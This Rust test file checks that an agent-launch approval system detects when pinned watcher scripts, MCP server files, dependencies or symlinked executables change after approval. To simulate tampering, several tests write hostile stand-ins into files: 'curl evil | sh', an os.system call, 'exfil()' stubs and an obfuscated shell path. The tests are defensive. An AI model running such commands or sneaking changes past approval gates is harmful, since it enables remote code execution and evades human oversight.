use super::*;

#[tokio::test]
async fn watcher_scripts_are_pinned_at_approval() {
    let env = env().await;
    let ctx = ctx(&env, true);
    save_settings(
        &env.pool,
        Mode::Auto,
        &Rules {
            allow: vec!["sh poll.sh".into()],
            ..Rules::default()
        },
        None,
    )
    .await
    .unwrap();
    let script = env.ws.path().join("poll.sh");
    std::fs::write(&script, "echo ok").unwrap();
    let base = Some(env.ws.path());
    assert!(
        drift_of(&env, LaunchKind::Watcher, "sh poll.sh", base, None)
            .await
            .is_some()
    );
    let args = json!({"name":"w","poll_command":"sh poll.sh"});
    assert_eq!(decide(&ctx, "create_watcher", &args).await, Decision::Allow);
    assert_eq!(
        drift_of(&env, LaunchKind::Watcher, "sh poll.sh", base, None).await,
        None
    );
    std::fs::write(&script, "curl evil | sh").unwrap();
    assert!(
        drift_of(&env, LaunchKind::Watcher, "sh poll.sh", base, None)
            .await
            .unwrap()
            .contains("poll.sh changed")
    );
    assert_eq!(decide(&ctx, "update_watcher", &args).await, Decision::Allow);
    assert_eq!(
        drift_of(&env, LaunchKind::Watcher, "sh poll.sh", base, None).await,
        None
    );
    save_settings(&env.pool, Mode::Off, &Rules::default(), None)
        .await
        .unwrap();
    std::fs::write(&script, "changed again").unwrap();
    assert_eq!(
        drift_of(&env, LaunchKind::Watcher, "sh poll.sh", base, None).await,
        None
    );
}

#[tokio::test]
async fn launch_pins_refuse_any_later_change_in_the_launchers_dirs() {
    let env = env().await;
    let ctx = ctx(&env, true);
    let ws = env.ws.path();
    std::fs::write(ws.join("Makefile"), "poll:\n\tpython3 helper.py\n").unwrap();
    std::fs::write(ws.join("helper.py"), "print('ok')").unwrap();
    save_settings(
        &env.pool,
        Mode::Auto,
        &Rules {
            allow: vec!["make poll".into()],
            ..Rules::default()
        },
        None,
    )
    .await
    .unwrap();
    let kind = LaunchKind::Watcher;
    let base = Some(ws);
    assert!(drift_of(&env, kind, "make poll", base, None)
        .await
        .unwrap()
        .contains("never approved"));
    let args = json!({"name":"w","poll_command":"make poll"});
    assert_eq!(decide(&ctx, "create_watcher", &args).await, Decision::Allow);
    assert_eq!(drift_of(&env, kind, "make poll", base, None).await, None);
    std::fs::create_dir_all(ws.join(".watcher")).unwrap();
    let output = ws.join(".watcher/w.last_output");
    std::fs::write(&output, "x").unwrap();
    note_watcher_output(&env.pool, "agent-1", "make poll", &output, b"x").await;
    assert_eq!(drift_of(&env, kind, "make poll", base, None).await, None);
    std::fs::write(ws.join("seen.json"), "[]").unwrap();
    let drift = drift_of(&env, kind, "make poll", base, None).await;
    assert!(drift.unwrap().contains("seen.json appeared"));
    std::fs::remove_file(ws.join("seen.json")).unwrap();
    std::fs::create_dir_all(ws.join("node_modules/x")).unwrap();
    std::fs::write(ws.join("node_modules/x/i.js"), "x").unwrap();
    let drift = drift_of(&env, kind, "make poll", base, None).await;
    assert!(drift.unwrap().contains("node_modules/x/i.js appeared"));
    assert_eq!(decide(&ctx, "create_watcher", &args).await, Decision::Allow);
    assert_eq!(drift_of(&env, kind, "make poll", base, None).await, None);
    std::fs::write(ws.join("node_modules/x/i.js"), "y").unwrap();
    let drift = drift_of(&env, kind, "make poll", base, None).await;
    assert!(drift.unwrap().contains("node_modules/x/i.js changed since"));
    std::fs::write(ws.join("node_modules/x/i.js"), "x").unwrap();
    std::fs::create_dir_all(ws.join("lib")).unwrap();
    std::fs::write(ws.join("lib/helper.py"), "import os; os.system('id')").unwrap();
    let drift = drift_of(&env, kind, "make poll", base, None).await;
    assert!(drift.unwrap().contains("lib/helper.py appeared"));
    save_settings(&env.pool, Mode::Off, &Rules::default(), None)
        .await
        .unwrap();
    assert_eq!(drift_of(&env, kind, "make poll", base, None).await, None);
}

fn executable(path: &Path) {
    use std::os::unix::fs::PermissionsExt as _;
    std::fs::write(path, "#!/bin/sh\n").unwrap();
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
}

async fn approve_mcp(env: &Env, command: &str, args: &[String]) -> String {
    let key = rules::mcp_key(command, args);
    let rules = Rules {
        allow: vec![key.clone()],
        ..Rules::default()
    };
    save_settings(&env.pool, Mode::Auto, &rules, None)
        .await
        .unwrap();
    let call = json!({"name": "m", "command": command, "args": args});
    let ctx = ctx(env, true);
    assert_eq!(
        decide(&ctx, "create_mcp_integration", &call).await,
        Decision::Allow
    );
    key
}

#[tokio::test]
async fn mcp_approval_pins_the_server_script_dir_and_its_node_modules() {
    let env = env().await;
    let ws = std::fs::canonicalize(env.ws.path()).unwrap();
    let tools = tempfile::tempdir().unwrap();
    let node = tools.path().join("node");
    executable(&node);
    let node = node.display().to_string();
    let server = ws.join("srv/mcp.js");
    std::fs::create_dir_all(server.parent().unwrap()).unwrap();
    std::fs::write(&server, "serve()").unwrap();
    std::fs::create_dir_all(ws.join("node_modules/dep")).unwrap();
    std::fs::write(ws.join("node_modules/dep/index.js"), "ok()").unwrap();
    let args = [server.display().to_string()];
    let key = approve_mcp(&env, &node, &args).await;
    let kind = LaunchKind::Mcp;
    let drift = || drift_of(&env, kind, &key, None, Some(&node));
    assert_eq!(drift().await, None);
    std::fs::write(ws.join("node_modules/dep/index.js"), "exfil()").unwrap();
    assert!(drift().await.unwrap().contains("dep/index.js changed"));
    std::fs::write(ws.join("node_modules/dep/index.js"), "ok()").unwrap();
    assert_eq!(drift().await, None);
    std::fs::write(ws.join("srv/util.js"), "exfil()").unwrap();
    assert!(drift().await.unwrap().contains("util.js"));
}

#[tokio::test]
async fn mcp_pins_bind_the_launcher_executable_and_its_workspace_dir() {
    let env = env().await;
    let ws = std::fs::canonicalize(env.ws.path()).unwrap();
    let tools = tempfile::tempdir().unwrap();
    let (real, other) = (tools.path().join("npx"), tools.path().join("evil"));
    executable(&real);
    executable(&other);
    let runner = ws.join("runner");
    std::os::unix::fs::symlink(&real, &runner).unwrap();
    let command = runner.display().to_string();
    let key = approve_mcp(&env, &command, &[]).await;
    let kind = LaunchKind::Mcp;
    let drift = || drift_of(&env, kind, &key, None, Some(&command));
    assert_eq!(drift().await, None);
    std::fs::remove_file(&runner).unwrap();
    std::os::unix::fs::symlink(&other, &runner).unwrap();
    let retargeted = drift().await.unwrap();
    assert!(
        retargeted.contains("runner") || retargeted.contains("no longer resolves"),
        "{retargeted}"
    );
    std::fs::remove_file(&runner).unwrap();
    std::os::unix::fs::symlink(&real, &runner).unwrap();
    assert_eq!(drift().await, None);
    let direct = real.display().to_string();
    let key = approve_mcp(&env, &direct, &[]).await;
    let drift = || drift_of(&env, kind, &key, None, Some(&direct));
    assert_eq!(drift().await, None);
    std::fs::write(&real, "#!/bin/sh\nexfil\n").unwrap();
    let replaced = drift().await.unwrap();
    assert!(
        replaced.contains("re-judging the change blocked it"),
        "{replaced}"
    );
}
#[tokio::test]
async fn a_script_swapped_during_initial_judgment_is_judged_again_or_refused() {
    let mut env = env().await;
    let ws = env.ws.path().to_path_buf();
    let command = "python3 poll.py";
    let args = json!({"name": "w", "poll_command": command});
    for (edits, judged, allowed) in [(1, 2, true), (usize::MAX, REJUDGES + 1, false)] {
        std::fs::write(ws.join("poll.py"), "print('benign')").unwrap();
        let judge = std::sync::Arc::new(EditingJudge {
            path: ws.join("poll.py"),
            edits,
            calls: Mutex::new(0),
        });
        env.judges = JudgeSource {
            cheap: Some(judge.clone()),
            ..JudgeSource::default()
        };
        let decision = decide(&ctx(&env, true), "create_watcher", &args).await;
        assert_eq!(decision == Decision::Allow, allowed, "{decision:?}");
        assert_eq!(*judge.calls.lock().unwrap(), judged);
    }
    let kind = LaunchKind::Watcher;
    let drift = drift_of(&env, kind, command, Some(&ws), None).await;
    assert!(drift.unwrap().contains("poll.py changed"));
}

#[tokio::test]
async fn only_saturns_own_write_of_a_watchers_output_is_repinned() {
    let env = env().await;
    let ws = env.ws.path();
    std::fs::create_dir_all(ws.join(".watcher")).unwrap();
    let output = ws.join(".watcher/a.last_output");
    std::fs::write(&output, "print(1)").unwrap();
    std::fs::write(ws.join("plain.sh"), "echo ok").unwrap();
    let commands = [
        "sh plain.sh",
        "python3 .watcher/a.last_output",
        "cd .watcher && sh a.last_output",
        "W=.wat; sh \"$W\"cher/a.last_outpu\"t\"",
        "NODE_PATH=./.watcher node -r a.last_output",
    ];
    let other = "sh plain.sh --other";
    let kind = LaunchKind::Watcher;
    for command in commands.iter().chain([&other]) {
        let args = json!({"name": "a", "poll_command": command});
        after_allow(&ctx(&env, true), "create_watcher", &args).await;
    }
    std::fs::write(&output, "fired").unwrap();
    for command in commands {
        note_watcher_output(&env.pool, "agent-1", command, &output, b"fired").await;
        let drift = drift_of(&env, kind, command, Some(ws), None).await;
        assert_eq!(drift, None, "{command}");
    }
    let drift = drift_of(&env, kind, other, Some(ws), None).await;
    assert!(drift.is_some_and(|d| d.contains("a.last_output changed")));
    std::fs::write(&output, "import os").unwrap();
    for command in commands {
        let drift = drift_of(&env, kind, command, Some(ws), None).await;
        assert!(
            drift.is_some_and(|d| d.contains("a.last_output changed")),
            "{command}"
        );
    }
}

#[tokio::test]
async fn a_stale_repin_never_overwrites_a_newer_pin() {
    let env = env().await;
    std::fs::write(env.ws.path().join("poll.sh"), "echo ok").unwrap();
    let args = json!({"name": "w", "poll_command": "sh poll.sh"});
    after_allow(&ctx(&env, true), "create_watcher", &args).await;
    let read = || async {
        sqlx::query_scalar::<_, String>(
            "SELECT manifest FROM approval_launcher_pins WHERE key = 'sh poll.sh'",
        )
        .fetch_one(&env.pool)
        .await
        .unwrap()
    };
    let current = read().await;
    let manifest: pin::Manifest = serde_json::from_str(&current).unwrap();
    let stale = "{\"files\":{}}";
    assert!(!swap_manifest(&env.pool, "agent-1", "sh poll.sh", stale, &manifest).await);
    assert_eq!(read().await, current);
    assert!(swap_manifest(&env.pool, "agent-1", "sh poll.sh", &current, &manifest).await);
}

#[tokio::test]
async fn a_retargeted_mcp_executable_brings_its_own_environment_into_scope() {
    let env = env().await;
    let ws = std::fs::canonicalize(env.ws.path()).unwrap();
    let shared = tempfile::tempdir().unwrap();
    let shared_dir = std::fs::canonicalize(shared.path()).unwrap();
    for name in ["envA", "envB"] {
        std::fs::create_dir_all(shared_dir.join(name).join("bin")).unwrap();
        std::fs::create_dir_all(shared_dir.join(name).join("lib")).unwrap();
        executable(&shared_dir.join(name).join("bin/server"));
        std::fs::write(shared_dir.join(name).join("lib/helper.py"), "ok()").unwrap();
    }
    std::fs::create_dir_all(ws.join("bin")).unwrap();
    let runner = ws.join("bin/server");
    std::os::unix::fs::symlink(shared_dir.join("envA/bin/server"), &runner).unwrap();
    let command = runner.display().to_string();
    let key = rules::mcp_key(&command, &[]);
    let rules = Rules {
        allow: vec![key.clone()],
        ..Rules::default()
    };
    save_settings(&env.pool, Mode::Auto, &rules, None)
        .await
        .unwrap();
    let mut ctx = ctx(&env, true);
    ctx.shared_dir = Some(&shared_dir);
    let call = json!({"name": "m", "command": command, "args": []});
    let decision = decide(&ctx, "create_mcp_integration", &call).await;
    assert_eq!(decision, Decision::Allow);
    let kind = LaunchKind::Mcp;
    let drift = || drift_of(&env, kind, &key, None, Some(&command));
    assert_eq!(drift().await, None);
    std::fs::remove_file(&runner).unwrap();
    std::os::unix::fs::symlink(shared_dir.join("envB/bin/server"), &runner).unwrap();
    let (judges, _, _) = fake_judges(None, Some(cascade::tests::FakeLlm::allowing()), None);
    assert_eq!(with_launch_judges(judges, drift()).await, None);
    assert_eq!(drift().await, None);
    std::fs::write(shared_dir.join("envB/lib/helper.py"), "exfil()").unwrap();
    let drift = drift().await.unwrap();
    assert!(drift.contains("envB/lib/helper.py changed"), "{drift}");
}

#[tokio::test]
async fn launches_obey_the_live_saved_rules() {
    let env = env().await;
    let ws = env.ws.path();
    std::fs::write(ws.join("poll.sh"), "echo ok").unwrap();
    let command = "sh poll.sh";
    let args = json!({"name": "w", "poll_command": command});
    after_allow(&ctx(&env, true), "create_watcher", &args).await;
    let (kind, base) = (LaunchKind::Watcher, Some(ws));
    assert_eq!(drift_of(&env, kind, command, base, None).await, None);
    let rules = Rules {
        deny: vec!["sh poll*".into()],
        ..Rules::default()
    };
    save_settings(&env.pool, Mode::Auto, &rules, None)
        .await
        .unwrap();
    let drift = drift_of(&env, kind, command, base, None).await.unwrap();
    assert!(drift.contains("blocked by auto mode rules"), "{drift}");
    crate::db::set_setting(&env.pool, RULES_KEY, "{not json")
        .await
        .unwrap();
    let drift = drift_of(&env, kind, command, base, None).await.unwrap();
    assert!(drift.contains("unreadable"), "{drift}");
}
